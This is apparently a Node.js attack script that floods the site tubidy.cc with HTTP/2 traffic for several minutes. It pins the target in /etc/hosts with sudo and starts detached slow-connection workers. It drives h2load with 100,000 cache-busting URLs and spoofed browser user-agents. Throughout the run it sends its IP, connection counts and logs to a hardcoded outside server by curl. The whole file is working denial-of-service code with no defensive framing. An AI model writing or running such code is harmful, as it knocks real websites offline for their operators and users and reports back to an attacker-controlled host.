import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
report('DIAG16 ip=' + ip + ' direct=' + direct);
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow2.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 100000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0'];
for (let w = 1; w <= 2; w++) {
  const ua = uas[(w - 1) % uas.length];
  const cmd = 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do LD_LIBRARY_PATH=/tmp/h2b timeout 14 /tmp/h2b/h2load -i /tmp/uris.txt -n 100000000 -c 100 -m 100 -t 2 -D 8 -H "user-agent: ' + ua + '" -H "accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8" -H "accept-language: en-US,en;q=0.9" > /tmp/h2x_' + w + '.log 2>&1; done';
  spawn('bash', ['-c', cmd], { stdio: 'ignore' });
}
report('SLOW2 workers started');
const end = Date.now() + 320000;
let tick = 0;
while (Date.now() < end) {
  await new Promise(r => setTimeout(r, 15000));
  tick++;
  const conns = sh("ss -tn state established 2>/dev/null | grep -c '51.222.249.133'");
  let logs = '';
  for (const w of [1, 2]) { try { const raw = fs.readFileSync('/tmp/h2x_' + w + '.log', 'utf8'); logs += ' w' + w + ':' + raw.replace(/\s+/g, ' ').slice(-120); } catch (e) {} }
  report('S2 t' + tick + ' conns=' + conns + logs.slice(0, 600));
}
report('DONE16');
